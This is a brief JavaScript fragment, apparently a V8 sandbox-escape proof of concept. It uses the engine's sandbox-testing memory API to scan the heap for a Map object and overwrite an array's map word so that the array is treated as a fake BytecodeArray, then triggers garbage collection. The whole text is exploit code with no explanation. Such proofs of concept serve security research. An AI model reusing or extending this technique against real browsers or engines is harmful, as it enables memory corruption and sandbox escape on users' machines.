const memory = new DataView(new Sandbox.MemoryView(0, 2**32));
function setupFakeBytecodeArray() {
  const fakeObj = new Array().fill();
  const fakeAddr = Sandbox.getAddressOf(fakeObj);
  for (let addr = 0x800; addr < 0x10000; addr += 4) {
    if (Sandbox.getInstanceTypeOfObjectAt(addr) === "MAP_TYPE") {
      memory.setUint32(fakeAddr, addr | 1, true);
      if (Sandbox.getInstanceTypeOfObjectAt(fakeAddr) === "BYTECODE_ARRAY_TYPE") {
        break;
      }
    }
  }
}
setupFakeBytecodeArray();
gc();
